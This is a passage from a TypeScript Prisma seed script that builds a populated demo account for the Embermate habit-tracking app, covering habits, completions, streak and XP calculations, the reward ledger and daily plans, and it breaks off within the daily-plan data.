/**
 * Comprehensive demo data seed script for Embermate.
 *
 * Creates a fully populated, screenshot-ready demo account with realistic data
 * across every major module: habits, completions, daily plans, journal entries,
 * rewards, budgets, identities, badges, notifications, reminders, and weekly
 * behavioral reviews (weeks 2–6 anchored to the account creation date).
 *
 * Usage:
 *   pnpm db:seed:demo
 *
 * This script is idempotent — running it multiple times will not create
 * duplicate records. The user row, subscription trial, and weekly reviews are
 * upserted (updated in place by stable unique keys); everything else is wiped
 * and re-seeded so the demo dataset always reflects the latest definition.
 */

import { createRequire } from 'module';
const require = createRequire(import.meta.url);
import { PrismaClient, type RewardTransactionType } from '@prisma/client';
import * as bcrypt from 'bcryptjs';
import { prismaClientOptions } from '../src/core/database/prisma-client-options';

// ---------------------------------------------------------------------------
// Constants
// ---------------------------------------------------------------------------

const SALT_ROUNDS = 12;
const COINS_FULL = 10;
const COINS_MINIMUM = 3;
const COINS_EMERGENCY = 2;
const STREAK_MILESTONES: Record<number, number> = {
  3: 5,
  7: 25,
  14: 50,
  30: 100,
  60: 250,
  100: 500,
};
const XP_PER_COMPLETION = 10;
const INITIAL_XP_NEEDED = 100;
const XP_INCREMENT_PER_LEVEL = 50;

const DEMO_EMAIL = 'test@gmail.com';
const DEMO_PASSWORD = 'Test@123';
const DEMO_ID = 'demo-user-showcase';

/**
 * Demo account is created 48 days ago (UTC midnight) so the weekly-review
 * lifecycle has real history: Week 1 = [createdAt, createdAt+6], Week N =
 * [createdAt+(N-1)*7, createdAt+(N-1)*7+6] — matching userWeekRangeFor().
 * The weekly reviews below anchor to this date, so seeded rows land exactly on
 * the anchored completed weeks 2–6.
 */
const DEMO_CREATED_AT = daysAgo(48);
const TRIAL_DURATION_DAYS = 7;

/** Day keys for an anchored user-week (week 1 = account creation week). */
function anchoredWeek(weekNumber: number): {
  weekStart: string;
  weekEnd: string;
} {
  const startMs = DEMO_CREATED_AT.getTime() + (weekNumber - 1) * 7 * 86_400_000;
  return {
    weekStart: dateToStr(new Date(startMs)),
    weekEnd: dateToStr(new Date(startMs + 6 * 86_400_000)),
  };
}

// ---------------------------------------------------------------------------
// Date helpers
// ---------------------------------------------------------------------------

function dateToStr(d: Date): string {
  return d.toISOString().split('T')[0];
}

function daysAgo(n: number): Date {
  const d = new Date();
  d.setUTCDate(d.getUTCDate() - n);
  d.setUTCHours(0, 0, 0, 0);
  return d;
}

function dayOfWeek(date: Date): string {
  return ['Sun', 'Mon', 'Tue', 'Wed', 'Thu', 'Fri', 'Sat'][date.getUTCDay()];
}

// ---------------------------------------------------------------------------
// Habit config type
// ---------------------------------------------------------------------------

interface HabitConfig {
  title: string;
  subtitle?: string;
  icon: string;
  iconColor: string;
  iconBg: string;
  category: string;
  priority: string;
  goal: number;
  unit: string;
  scheduledTime: string;
  location?: string;
  fullBehavior: string;
  minimumBehavior: string;
  emergencyMinimum: string;
  scheduleType: string;
  scheduleDays?: string[];
  weight: number;
  createdDaysAgo?: number;
}

// ---------------------------------------------------------------------------
// Habit definitions
// ---------------------------------------------------------------------------

const HABIT_CONFIGS: HabitConfig[] = [
  {
    title: 'Drink 3L Water',
    icon: 'water',
    iconColor: '#38BDF8',
    iconBg: 'rgba(56,189,248,0.2)',
    category: 'Health',
    priority: 'High',
    goal: 3,
    unit: 'liters',
    scheduledTime: '07:00',
    location: 'Everywhere',
    fullBehavior: 'Drink 3 liters of water throughout the day',
    minimumBehavior: 'Drink 1 glass of water right now',
    emergencyMinimum: 'Take 3 sips of water',
    scheduleType: 'daily',
    weight: 0.95,
  },
  {
    title: 'Morning Workout',
    icon: 'barbell',
    iconColor: '#EF4444',
    iconBg: 'rgba(239,68,68,0.2)',
    category: 'Fitness',
    priority: 'High',
    goal: 1,
    unit: 'session',
    scheduledTime: '06:30',
    location: 'Home Gym',
    fullBehavior: 'Complete a full 45-minute workout session',
    minimumBehavior: 'Do 10 push-ups and stretch for 2 minutes',
    emergencyMinimum: 'Do 5 squats',
    scheduleType: 'specific_days',
    scheduleDays: ['Mon', 'Tue', 'Wed', 'Thu', 'Fri'],
    weight: 0.9,
  },
  {
    title: 'Read 30 Minutes',
    icon: 'book',
    iconColor: '#F59E0B',
    iconBg: 'rgba(245,158,11,0.2)',
    category: 'Learning',
    priority: 'Medium',
    goal: 30,
    unit: 'minutes',
    scheduledTime: '20:00',
    location: 'Bedroom',
    fullBehavior: 'Read for 30 minutes of focused, uninterrupted reading',
    minimumBehavior: 'Read 2 pages of a book',
    emergencyMinimum: 'Read 1 paragraph',
    scheduleType: 'daily',
    weight: 0.8,
  },
  {
    title: 'Meditate',
    icon: 'flower',
    iconColor: '#A855F7',
    iconBg: 'rgba(168,85,247,0.2)',
    category: 'Mindfulness',
    priority: 'Medium',
    goal: 10,
    unit: 'minutes',
    scheduledTime: '06:00',
    location: 'Living Room',
    fullBehavior: 'Meditate for 10 minutes with guided or silent focus',
    minimumBehavior: 'Take 5 deep breaths with eyes closed',
    emergencyMinimum: 'Pause and take 3 conscious breaths',
    scheduleType: 'daily',
    weight: 0.85,
  },
  {
    title: 'Journal',
    icon: 'create',
    iconColor: '#10B981',
    iconBg: 'rgba(16,185,129,0.2)',
    category: 'Personal',
    priority: 'Low',
    goal: 1,
    unit: 'entry',
    scheduledTime: '21:30',
    fullBehavior: 'Write a thoughtful journal entry reflecting on the day',
    minimumBehavior: 'Write 3 sentences about how today went',
    emergencyMinimum: 'Write 1 sentence',
    scheduleType: 'daily',
    weight: 0.7,
  },
  {
    title: 'Deep Work Session',
    icon: 'rocket',
    iconColor: '#6366F1',
    iconBg: 'rgba(99,102,241,0.2)',
    category: 'Productivity',
    priority: 'High',
    goal: 2,
    unit: 'hours',
    scheduledTime: '09:00',
    location: 'Office',
    fullBehavior: 'Complete a 2-hour deep work session with no distractions',
    minimumBehavior: 'Work with focus for 25 minutes (one Pomodoro)',
    emergencyMinimum: 'Spend 10 minutes on the most important task',
    scheduleType: 'specific_days',
    scheduleDays: ['Mon', 'Tue', 'Wed', 'Thu', 'Fri'],
    weight: 0.85,
  },
  {
    title: 'Sleep Before 11 PM',
    icon: 'moon',
    iconColor: '#8B5CF6',
    iconBg: 'rgba(139,92,246,0.2)',
    category: 'Health',
    priority: 'Medium',
    goal: 1,
    unit: 'night',
    scheduledTime: '22:30',
    fullBehavior: 'Be in bed with lights off by 11 PM',
    minimumBehavior: 'Start winding down by 11 PM (screens off)',
    emergencyMinimum: 'Set an alarm for 11 PM to remind yourself',
    scheduleType: 'daily',
    weight: 0.82,
  },
  {
    title: 'Learn Arabic Vocabulary',
    icon: 'language',
    iconColor: '#14B8A6',
    iconBg: 'rgba(20,184,166,0.2)',
    category: 'Learning',
    priority: 'Low',
    goal: 10,
    unit: 'words',
    scheduledTime: '19:00',
    fullBehavior: 'Learn and review 10 Arabic vocabulary words',
    minimumBehavior: 'Review 3 Arabic words from your list',
    emergencyMinimum: 'Look at 1 Arabic word and its meaning',
    scheduleType: 'daily',
    weight: 0.95,
    createdDaysAgo: 10,
  },
  {
    title: 'Walk 8,000 Steps',
    icon: 'walk',
    iconColor: '#F97316',
    iconBg: 'rgba(249,115,22,0.2)',
    category: 'Fitness',
    priority: 'Medium',
    goal: 8000,
    unit: 'steps',
    scheduledTime: '17:00',
    location: 'Neighborhood',
    fullBehavior: 'Walk at least 8,000 steps throughout the day',
    minimumBehavior: 'Take a 10-minute walk outside',
    emergencyMinimum: 'Walk around the block once',
    scheduleType: 'daily',
    weight: 0.75,
  },
  {
    title: 'Gratitude Practice',
    icon: 'heart',
    iconColor: '#EC4899',
    iconBg: 'rgba(236,72,153,0.2)',
    category: 'Personal',
    priority: 'Low',
    goal: 3,
    unit: 'things',
    scheduledTime: '21:00',
    fullBehavior: 'Write down 3 things you are grateful for today',
    minimumBehavior: 'Think of 1 thing you are grateful for',
    emergencyMinimum: 'Acknowledge 1 positive thing from today',
    scheduleType: 'daily',
    weight: 0.65,
  },
];

// ---------------------------------------------------------------------------
// Streak calculation (mirrors streak.utils.ts)
// ---------------------------------------------------------------------------

function calculateStreaks(completionDates: string[]) {
  if (completionDates.length === 0)
    return { currentStreak: 0, longestStreak: 0 };

  const sortedDates = [...new Set(completionDates)].sort(
    (a, b) => new Date(b).getTime() - new Date(a).getTime(),
  );

  const todayStr = dateToStr(new Date());
  const yesterdayStr = dateToStr(daysAgo(1));
  const latestDate = sortedDates[0];
  const isRecent = latestDate === todayStr || latestDate === yesterdayStr;

  let longestStreak = 0;
  const ascendingDates = [...sortedDates].reverse();
  let prevDate: Date | null = null;
  let tempStreak = 0;

  for (const dateStr of ascendingDates) {
    const currentDate = new Date(dateStr);
    if (prevDate) {
      const diffDays = Math.ceil(
        Math.abs(currentDate.getTime() - prevDate.getTime()) / 86400000,
      );
      tempStreak = diffDays === 1 ? tempStreak + 1 : 1;
    } else {
      tempStreak = 1;
    }
    longestStreak = Math.max(longestStreak, tempStreak);
    prevDate = currentDate;
  }

  let currentStreak = 0;
  if (isRecent) {
    let currentTemp = 0;
    let expectedDate = new Date(latestDate);
    for (const dateStr of sortedDates) {
      const actualDate = new Date(dateStr);
      const diffDays = Math.ceil(
        Math.abs(expectedDate.getTime() - actualDate.getTime()) / 86400000,
      );
      if (diffDays <= currentTemp) {
        currentTemp++;
        expectedDate = new Date(actualDate.getTime() - 86400000);
      } else {
        break;
      }
    }
    currentStreak = currentTemp;
  }

  return { currentStreak, longestStreak };
}

// ---------------------------------------------------------------------------
// XP / Level calculation
// ---------------------------------------------------------------------------

function calculateLevel(totalXp: number) {
  let level = 1;
  let xp = totalXp;
  let needed = INITIAL_XP_NEEDED;
  while (xp >= needed) {
    xp -= needed;
    level++;
    needed = INITIAL_XP_NEEDED + (level - 1) * XP_INCREMENT_PER_LEVEL;
  }
  return { level, remainingXp: xp, neededXp: needed };
}

// ---------------------------------------------------------------------------
// Eligibility + seeded random
// ---------------------------------------------------------------------------

function isEligibleDay(config: HabitConfig, date: Date): boolean {
  if (config.scheduleType === 'specific_days' && config.scheduleDays) {
    return config.scheduleDays.includes(dayOfWeek(date));
  }
  return true;
}

function seededRandom(seed: string): number {
  let hash = 0;
  for (let i = 0; i < seed.length; i++) {
    hash = (hash << 5) - hash + seed.charCodeAt(i);
    hash |= 0;
  }
  return Math.abs(((hash * 9301 + 49297) % 233280) / 233280);
}

// ---------------------------------------------------------------------------
// Prisma client
// ---------------------------------------------------------------------------

const prisma = new PrismaClient(prismaClientOptions);

// ---------------------------------------------------------------------------
// Main
// ---------------------------------------------------------------------------

async function main() {
  console.log('\n🌱 Embermate Demo Seed Script');
  console.log('━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━\n');

  await cleanupDemoData();
  const user = await createDemoUser();
  console.log('✓ Demo user created (upserted)');

  const subscriptionCount = await seedSubscription(user.id);
  console.log(`✓ ${subscriptionCount} active trial subscription`);

  const habitRecords = await createHabits(user.id);
  console.log(`✓ ${habitRecords.length} habits created`);

  // Generate completions in memory, then batch insert
  const allCompletions = generateCompletions(habitRecords);
  await batchInsertCompletions(allCompletions);
  console.log(`✓ ${allCompletions.length} completions generated`);

  // Compute stats
  const stats = computeStats(habitRecords, allCompletions);
  const { level } = calculateLevel(stats.totalXp);
  // coins = ledger earnings only (no bonus additions outside ledger)
  await prisma.user.update({
    where: { id: user.id },
    data: {
      coins: stats.ledgerCoins,
      xp: stats.totalXp,
      level,
      longestStreak: stats.longestStreak,
      totalHabits: habitRecords.length,
      completionRate: parseFloat(
        (
          allCompletions.filter((c) => c.status).length /
          Math.max(allCompletions.length, 1)
        ).toFixed(2),
      ),
    },
  });
  console.log(
    `✓ Stats: Level ${level}, ${stats.totalXp} XP, ${stats.ledgerCoins} coins, ${stats.longestStreak}d streak`,
  );

  const ledgerCount = await seedRewardLedger(
    user.id,
    habitRecords,
    allCompletions,
  );
  console.log(`✓ ${ledgerCount} ledger entries`);

  const planCount = await seedDailyPlans(user.id, habitRecords);
  console.log(`✓ ${planCount} daily plan tasks`);

  const journalCount = await seedJournalEntries(user.id);
  console.log(`✓ ${journalCount} journal entries`);

  const shopResult = await seedRewardShop(user.id);
  console.log(
    `✓ ${shopResult.items} shop items, ${shopResult.redemptions} redemptions`,
  );

  // Final coin balance = ledger earnings (computed directly, not from DB aggregate)
  const finalCoins = stats.ledgerCoins - shopResult.totalSpent;
  await prisma.user.update({
    where: { id: user.id },
    data: { coins: finalCoins },
  });

  const budgetCount = await seedBudgets(user.id);
  console.log(`✓ ${budgetCount} budget records`);

  const identityCount = await seedIdentities(user.id, habitRecords);
  console.log(`✓ ${identityCount} identities`);

  const badgeCount = await seedBadges(user.id);
  console.log(`✓ ${badgeCount} user badges`);

  const notifCount = await seedNotifications(user.id);
  console.log(`✓ ${notifCount} notifications`);

  const reminderCount = await seedReminders(user.id, habitRecords);
  console.log(`✓ ${reminderCount} reminders`);

  const reviewCount = await seedWeeklyReviews(user.id);
  console.log(`✓ ${reviewCount} weekly reviews`);

  const bundleCount = await seedTemptationBundles(user.id, habitRecords);
  console.log(`✓ ${bundleCount} temptation bundles`);

  console.log('\n━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━');
  console.log('✅ Demo dataset ready!\n');
  console.log(`  Email:    ${DEMO_EMAIL}`);
  console.log(`  Password: ${DEMO_PASSWORD}\n`);
  console.log(`  Habits:       ${habitRecords.length}`);
  console.log(`  Completions:  ${allCompletions.length}`);
  console.log(`  Plan tasks:   ${planCount}`);
  console.log(`  Journal:      ${journalCount}`);
  console.log(`  Shop items:   ${shopResult.items}`);
  console.log(`  Redemptions:  ${shopResult.redemptions}`);
  console.log(`  Ledger:       ${ledgerCount}`);
  console.log(`  Budgets:      ${budgetCount}`);
  console.log(`  Identities:   ${identityCount}`);
  console.log(`  Badges:       ${badgeCount}`);
  console.log(`  Notifications:${notifCount}`);
  console.log(`  Reminders:    ${reminderCount}`);
  console.log(`  Reviews:      ${reviewCount}`);
  console.log(`  Bundles:      ${bundleCount}`);
  console.log(`  Subscription: TRIALING (${TRIAL_DURATION_DAYS} days)`);
  console.log(`  Level:        ${level}`);
  console.log(`  XP:           ${stats.totalXp}`);
  console.log(`  Coins:        ${finalCoins}`);
  console.log(`  Longest:      ${stats.longestStreak}d`);
  console.log('━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━\n');
}

// ---------------------------------------------------------------------------
// Cleanup
// ---------------------------------------------------------------------------

async function cleanupDemoData() {
  const existing = await prisma.user.findUnique({
    where: { email: DEMO_EMAIL },
    select: { id: true },
  });
  if (!existing) return;
  const uid = existing.id;

  await prisma.behavioralEvent.deleteMany({ where: { userId: uid } });
  await prisma.habitAdjustmentProposal.deleteMany({ where: { userId: uid } });
  // weeklyBehaviorReview is NOT deleted here — it is upsert-pruned below
  // (seedWeeklyReviews) so re-runs update rows instead of recreating them.
  await prisma.notificationDelivery.deleteMany({ where: { userId: uid } });
  await prisma.rewardRedemption.deleteMany({ where: { userId: uid } });
  await prisma.rewardLedger.deleteMany({ where: { userId: uid } });
  await prisma.streakFreeze.deleteMany({ where: { userId: uid } });
  await prisma.habitRewardAllocation.deleteMany({ where: { userId: uid } });
  await prisma.temptationBundle.deleteMany({ where: { userId: uid } });
  await prisma.userBadge.deleteMany({ where: { userId: uid } });
  await prisma.subscriptionWebhookEvent.deleteMany({ where: { userId: uid } });
  await prisma.paymentTransaction.deleteMany({ where: { userId: uid } });
  await prisma.userSubscription.deleteMany({ where: { userId: uid } });

  const identities = await prisma.identity.findMany({
    where: { userId: uid },
    select: { id: true },
  });
  for (const ident of identities) {
    await prisma.identityHabit.deleteMany({ where: { identityId: ident.id } });
  }
  await prisma.identity.deleteMany({ where: { userId: uid } });
  await prisma.journalEntry.deleteMany({ where: { userId: uid } });
  await prisma.dailyPlanTask.deleteMany({ where: { userId: uid } });
  await prisma.dailyPlan.deleteMany({ where: { userId: uid } });

  const budgets = await prisma.budget.findMany({
    where: { userId: uid },
    select: { id: true },
  });
  for (const b of budgets) {
    await prisma.budgetCategoryAllocation.deleteMany({
      where: { budgetId: b.id },
    });
    await prisma.budgetBreakdown.deleteMany({ where: { budgetId: b.id } });
  }
  await prisma.expense.deleteMany({ where: { userId: uid } });
  await prisma.income.deleteMany({ where: { userId: uid } });
  await prisma.budget.deleteMany({ where: { userId: uid } });
  await prisma.expenseCategory.deleteMany({ where: { userId: uid } });

  await prisma.completion.deleteMany({ where: { habit: { userId: uid } } });
  await prisma.reminder.deleteMany({ where: { user: { id: uid } } });
  await prisma.habit.deleteMany({ where: { userId: uid } });
  // The demo user row itself is kept and refreshed via upsert in createDemoUser.

  console.log('✓ Existing demo data cleaned up (user row retained)');
}

// ---------------------------------------------------------------------------
// Create user
// ---------------------------------------------------------------------------

async function createDemoUser() {
  const hashedPassword = await bcrypt.hash(DEMO_PASSWORD, SALT_ROUNDS);
  // Upsert by the fixed demo id: re-runs refresh the account in place and
  // never accumulate duplicate rows.
  const base = {
    name: 'Alex Morgan',
    email: DEMO_EMAIL,
    password: hashedPassword,
    timezone: 'America/New_York',
    coachEnabled: true,
    aiCoachEnabled: true,
    coachTone: 'BALANCED',
    coachFrequency: 'STANDARD',
    weeklyReviewEnabled: true,
    level: 1,
    xp: 0,
    coins: 0,
    longestStreak: 0,
    totalHabits: 0,
    completionRate: 0,
    createdAt: DEMO_CREATED_AT,
  };
  return prisma.user.upsert({
    where: { id: DEMO_ID },
    update: base,
    create: { id: DEMO_ID, ...base },
  });
}

/**
 * Demo trial: creates/refreshes a single TRIALING row (one per user, unique
 * userId). The account predates the trial system, so a fresh active trial is
 * granted explicitly to keep the showcase account accessible.
 */
async function seedSubscription(userId: string) {
  const now = new Date();
  const trialEnd = new Date(now.getTime() + TRIAL_DURATION_DAYS * 86_400_000);
  await prisma.userSubscription.upsert({
    where: { userId },
    update: {
      planId: 'TRIAL',
      status: 'TRIALING',
      currency: 'NGN',
      trialStartedAt: now,
      trialEndsAt: trialEnd,
      cancelAtPeriodEnd: false,
      cancelledAt: null,
      gracePeriodEndsAt: null,
    },
    create: {
      userId,
      planId: 'TRIAL',
      status: 'TRIALING',
      currency: 'NGN',
      trialStartedAt: now,
      trialEndsAt: trialEnd,
      cancelAtPeriodEnd: false,
    },
  });
  return 1;
}

// ---------------------------------------------------------------------------
// Create habits
// ---------------------------------------------------------------------------

async function createHabits(userId: string) {
  const records: Array<{
    id: string;
    title: string;
    config: HabitConfig;
    createdAt: Date;
  }> = [];
  for (const config of HABIT_CONFIGS) {
    const createdAt = config.createdDaysAgo
      ? daysAgo(config.createdDaysAgo)
      : daysAgo(42);
    const habit = await prisma.habit.create({
      data: {
        userId,
        title: config.title,
        subtitle: config.subtitle,
        icon: config.icon,
        iconColor: config.iconColor,
        iconBg: config.iconBg,
        category: config.category,
        priority: config.priority,
        goal: config.goal,
        unit: config.unit,
        scheduledTime: config.scheduledTime,
        location: config.location,
        fullBehavior: config.fullBehavior,
        minimumBehavior: config.minimumBehavior,
        emergencyMinimum: config.emergencyMinimum,
        scheduleType: config.scheduleType,
        scheduleDays: config.scheduleDays || [],
        streakBonusEnabled: true,
        identityBonusEnabled: true,
        rewardFundAmount: 5,
        createdAt,
      },
    });
    records.push({ id: habit.id, title: habit.title, config, createdAt });
  }
  return records;
}

// ---------------------------------------------------------------------------
// Generate completions (in memory)
// ---------------------------------------------------------------------------

type CompletionInput = {
  habitId: string;
  date: string;
  status: boolean;
  value: number;
  kind: 'FULL' | 'MINIMUM' | 'EMERGENCY';
};

function generateCompletions(
  habits: Array<{ id: string; config: HabitConfig; createdAt: Date }>,
) {
  const completions: CompletionInput[] = [];
  const todayStr = dateToStr(new Date());
  const todayCompleted = new Set<string>();

  for (const habit of habits) {
    // Use UTC date for created comparison
    const createdStr = new Date(habit.createdAt).toISOString().split('T')[0];

    for (let dayOffset = 42; dayOffset >= 0; dayOffset--) {
      const date = daysAgo(dayOffset);
      const dateStr = dateToStr(date);
      if (dateStr < createdStr) continue;
      if (!isEligibleDay(habit.config, date)) continue;

      // For today, force exactly 5 habits to be completed (first 5 in list)
      if (dateStr === todayStr) {
        if (todayCompleted.size < 5) {
          todayCompleted.add(habit.id);
          // Always complete the first 5 habits today
          completions.push({
            habitId: habit.id,
            date: dateStr,
            status: true,
            value: habit.config.goal,
            kind: 'FULL',
          });
        }
        // Remaining habits are NOT completed today
        continue;
      }

      // For past days, use weighted random
      const rand = seededRandom(`${habit.id}-${dateStr}`);
      if (rand < habit.config.weight) {
        let kind: 'FULL' | 'MINIMUM' | 'EMERGENCY' = 'FULL';
        const kr = seededRandom(`${habit.id}-${dateStr}-kind`);
        if (kr > 0.92) kind = 'EMERGENCY';
        else if (kr > 0.82) kind = 'MINIMUM';

        const value =
          kind === 'FULL'
            ? habit.config.goal
            : kind === 'MINIMUM'
              ? habit.config.goal * 0.5
              : habit.config.goal * 0.25;

        completions.push({
          habitId: habit.id,
          date: dateStr,
          status: true,
          value,
          kind,
        });
      }
    }
  }
  return completions;
}

// ---------------------------------------------------------------------------
// Batch insert completions
// ---------------------------------------------------------------------------

async function batchInsertCompletions(completions: CompletionInput[]) {
  // createMany doesn't return ids but that's fine
  // Process in chunks of 500 to avoid memory issues
  const CHUNK = 500;
  for (let i = 0; i < completions.length; i += CHUNK) {
    const chunk = completions.slice(i, i + CHUNK);
    await prisma.completion.createMany({
      data: chunk.map((c) => ({
        habitId: c.habitId,
        date: c.date,
        status: c.status,
        value: c.value,
        kind: c.kind,
      })),
    });
  }
}

// ---------------------------------------------------------------------------
// Compute stats
// ---------------------------------------------------------------------------

function computeStats(
  habits: Array<{ id: string; config: HabitConfig }>,
  completions: CompletionInput[],
) {
  let totalCoins = 0;
  let totalXp = 0;

  for (const c of completions) {
    totalCoins +=
      c.kind === 'FULL'
        ? COINS_FULL
        : c.kind === 'MINIMUM'
          ? COINS_MINIMUM
          : COINS_EMERGENCY;
    totalXp += XP_PER_COMPLETION;
  }

  let longestStreak = 0;
  let milestoneCoins = 0;
  for (const habit of habits) {
    const dates = completions
      .filter((c) => c.habitId === habit.id)
      .map((c) => c.date);
    const { longestStreak: ls } = calculateStreaks(dates);
    longestStreak = Math.max(longestStreak, ls);

    // Streak milestone bonuses (tracked in ledger)
    const fullDates = completions
      .filter((c) => c.habitId === habit.id && c.kind === 'FULL')
      .map((c) => c.date);
    const { longestStreak: fullLs } = calculateStreaks(fullDates);
    for (const [m, bonus] of Object.entries(STREAK_MILESTONES)) {
      if (fullLs >= Number(m)) milestoneCoins += bonus;
    }
  }

  // ledgerCoins = completion coins + milestone coins (all tracked in ledger)
  return {
    totalCoins,
    totalXp,
    longestStreak,
    ledgerCoins: totalCoins + milestoneCoins,
  };
}

// ---------------------------------------------------------------------------
// Seed reward ledger
// ---------------------------------------------------------------------------

async function seedRewardLedger(
  userId: string,
  habits: Array<{ id: string; title: string }>,
  completions: CompletionInput[],
) {
  // Build ledger entries in memory, then batch insert
  const entries: Array<{
    userId: string;
    amount: number;
    type: RewardTransactionType;
    referenceType?: string;
    idempotencyKey: string;
    description: string;
  }> = [];

  for (const c of completions) {
    const amount =
      c.kind === 'FULL'
        ? COINS_FULL
        : c.kind === 'MINIMUM'
          ? COINS_MINIMUM
          : COINS_EMERGENCY;
    const type =
      c.kind === 'FULL'
        ? 'HABIT_COMPLETION'
        : c.kind === 'MINIMUM'
          ? 'HABIT_MINIMUM_COMPLETION'
          : 'HABIT_EMERGENCY_COMPLETION';
    entries.push({
      userId,
      amount,
      type: type as RewardTransactionType,
      referenceType: 'COMPLETION',
      idempotencyKey: `comp:${c.habitId}:${c.date}:${c.kind}`,
      description: `${c.kind} completion on ${c.date}`,
    });
  }

  // Streak milestones
  for (const habit of habits) {
    const fullDates = completions
      .filter((c) => c.habitId === habit.id && c.kind === 'FULL')
      .map((c) => c.date);
    const { longestStreak } = calculateStreaks(fullDates);
    for (const [m, bonus] of Object.entries(STREAK_MILESTONES)) {
      if (longestStreak >= Number(m)) {
        entries.push({
          userId,
          amount: bonus,
          type: 'STREAK_MILESTONE',
          idempotencyKey: `sm:${habit.id}:${m}`,
          description: `${m}-day streak for "${habit.title}"`,
        });
      }
    }
  }

  // Batch insert ledger entries
  const CHUNK = 500;
  for (let i = 0; i < entries.length; i += CHUNK) {
    const chunk = entries.slice(i, i + CHUNK);
    await prisma.rewardLedger.createMany({ data: chunk });
  }

  return entries.length;
}

// ---------------------------------------------------------------------------
// Seed daily plans
// ---------------------------------------------------------------------------

async function seedDailyPlans(
  userId: string,
  habits: Array<{ id: string; title: string }>,
) {
  const water = habits.find((h) => h.title === 'Drink 3L Water');
  const workout = habits.find((h) => h.title === 'Morning Workout');
  const read = habits.find((h) => h.title === 'Read 30 Minutes');
  const deepWork = habits.find((h) => h.title === 'Deep Work Session');
  const journal = habits.find((h) => h.title === 'Journal');
  const meditation = habits.find((h) => h.title === 'Meditate');

  type TaskDef = {
    title: string;
    description: string;
    priority: 'HIGH' | 'MEDIUM' | 'LOW';
    status: 'PENDING' | 'COMPLETED' | 'SKIPPED';
    habitId?: string | null;
    startTime: string;
    endTime: string;
    durationMinutes: number;
  };

  const plans: Array<{
    date: Date;
    title: string;
    note: string | null;
    tasks: TaskDef[];
  }> = [
    {
      date: daysAgo(0),
      title: "Today's Focus",
      note: 'Stay consistent and keep building momentum.',
      tasks: [
        {
          title: 'Morning meditation',
          description: '10 minutes of mindful breathing',
          priority: 'HIGH',
          status: 'COMPLETED',
          habitId: meditation?.id,
          startTime: '06:00',
          endTime: '06:10',
          durationMinutes: 10,
        },
        {
          title: 'Drink 2L water by noon',
          description: 'Stay hydrated throughout the morning',
          priority: 'HIGH',
          status: 'COMPLETED',
          habitId: water?.id,
          startTime: '07:00',
          endTime: '12:00',
          durationMinutes: 300,
        },
        {
          title: 'Complete deep work session',
          description: 'Focus on the main project deliverable',
          priority: 'HIGH',
          status: 'COMPLETED',
          habitId: deepWork?.id,
          startTime: '09:00',
          endTime: '11:00',
          durationMinutes: 120,
        },
        {
          title: 'Morning workout',
          description: 'Full body strength training',
          priority: 'MEDIUM',
          status: 'PENDING',
          habitId: workout?.id,
          startTime: '17:00',
          endTime: '17:45',
          durationMinutes: 45,
        },
        {
          title: 'Read for 30 minutes',
          description: 'Continue reading "Atomic Habits"',
          priority: 'MEDIUM',
          status: 'PENDING',
          habitId: read?.id,
          startTime: '20:00',
          endTime: '20:30',
          durationMinutes: 30,
        },
        {
          title: 'Evening journal entry',
          description: 'Reflect on the day and write gratitude',
          priority: 'LOW',
          status: 'PENDING',
          habitId: journal?.id,
          startTime: '21:30',
          endTime: '21:45',
          durationMinutes: 15,
        },
        {
          title: 'Review weekly goals',
          description: "Check progress on this week's objectives",
          priority: 'LOW',
          status: 'PENDING',
          habitId: null,
          startTime: '22:00',
          endTime: '22:15',
          durationMinutes: 15,
        },
      ],
    },
    {
      date: daysAgo(-1),
      title: "Tomorrow's Plan",
      note: 'Prepare for a productive day.',
      tasks: [
        {
          title: 'Morning meditation',
          description: 'Start the day with 10 minutes of calm',
          priority: 'HIGH',
          status: 'PENDING',
          habitId: meditation?.id,
          startTime: '06:00',
          endTime: '06:10',
          durationMinutes: 10,
        },
        {
          title: 'Deep work: project deadline',
          description: 'Finish the API integration',
          priority: 'HIGH',
          status: 'PENDING',
          habitId: deepWork?.id,
          startTime: '09:00',
          endTime: '11:00',
          durationMinutes: 120,
        },
        {
          title: 'Evening workout',
          description: 'Cardio and stretching',
          priority: 'MEDIUM',
          status: 'PENDING',
          habitId: workout?.id,
          startTime: '17:30',
          endTime: '18:15',
          durationMinutes: 45,
        },
      ],
    },
    {
      date: daysAgo(1),
      title: "Yesterday's Review",
      note: 'Reflected on progress made.',
      tasks: [
        {
          title: 'Morning meditation',
          description: 'Guided breathing session',
          priority: 'HIGH',
          status: 'COMPLETED',
          habitId: meditation?.id,
          startTime: '06:00',
          endTime: '06:10',
          durationMinutes: 10,
        },
        {
          title: 'Morning workout',
          description: 'Upper body focus day',
          priority: 'HIGH',
          status: 'COMPLETED',
          habitId: workout?.id,
          startTime: '06:30',
          endTime: '07:15',
          durationMinutes: 45,
        },
        {
          title: 'Deep work session',
          description: 'Backend feature implementation',
          priority: 'HIGH',
          status: 'COMPLETED',
          habitId: deepWork?.id,
          startTime: '09:00',
          endTime: '11:00',
          durationMinutes: 120,
        },
        {
          title: 'Read 30 minutes',
          description: 'Chapter 5 of Atomic Habits',
          priority: 'MEDIUM',
          status: 'COMPLETED',
          habitId: read?.id,
          startTime: '20:00',
          endTime: '20:30',
          durationMinutes: 30,
        },
        {
          title: 'Evening journal',
          description: "Write about today's wins",
          priority: 'LOW',
          status: 'COMPLETED',
          habitId: journal?.id,
          startTime: '21:30',
          endTime: '21:45',
          durationMinutes: 15,
        },
      ],
    },
  ];

  // Add 2 more past days
  for (const offset of [2, 3]) {
    plans.push({
      date: daysAgo(offset),
      title: 'Daily Plan',
      note: null,
      tasks: [
        {
          title: 'Morning meditation',
          description: 'Silent meditation',
          priority: 'HIGH',
          status: 'COMPLETED',
          habitId: meditation?.id,
          startTime: '06:00',
          endTime: '06:10',
          durationMinutes: 10,
        },
        {
          title: 'Morning workout',
          description: 'Leg day',
          priority: 'HIGH',
          status: 'COMPLETED',
          habitId: workout?.id,
          startTime: '06:30',
          endTime: '07:15',
          durationMinutes: 45,
        },
        {
          title: 'Deep work',
          description: 'Code review and refactoring',
          priority: 'HIGH',
          status: 'COMPLETED',
          habitId: deepWork?.id,
          startTime: '09:00',
          endTime: '11:00',
          durationMinutes: 120,
        },
        {
          title: 'Read 30 minutes',
          description: 'Continue reading',
          priority: 'MEDIUM',
          status: 'COMPLETED',
          habitId: read?.id,
          startTime: '20:00',
